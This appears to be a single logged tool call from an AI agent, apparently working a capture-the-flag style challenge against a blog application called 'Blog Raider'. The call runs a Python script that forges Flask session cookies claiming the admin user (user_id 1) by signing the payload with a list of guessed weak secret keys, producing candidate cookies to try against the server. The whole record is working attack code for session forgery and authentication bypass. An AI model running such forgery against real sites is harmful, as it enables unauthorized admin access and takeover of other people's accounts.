# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用少量常见 Flask 密钥候选生成 admin 会话 Cookie 供服务端验证","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'PY'\nimport zlib,base64,hmac,hashlib,json\npayload={\"_fresh\":True,\"_id\":\"x\",\"_user_id\":\"1\"}\ns=base64.urlsafe_b64encode(zlib.compress(json.dumps(payload,separators=(',',':')).encode())).rstrip(b'=').decode()\nkeys=[\"secret\",\"secret_key\",\"dev\",\"development\",\"changeme\",\"flask\",\"super-secret\",\"supersecret\",\"key\",\"password\",\"admin\",\"test\",\"blog\",\"blograider\",\"Blog Raider\",\"raider\",\"secret123\",\"my-secret-key\",\"your-secret-key\",\"CHANGE_ME\",\"flask-secret\"]\nfor k in keys:\n    sig=base64.urlsafe_b64encode(hmac.new(k.encode(),s.encode(),hashlib.sha1).digest()).rstrip(b'=').decode()\n    print(k, s+'.'+sig)\nPY","timeout":30},"identifier":"forge_session_candidates"}
```

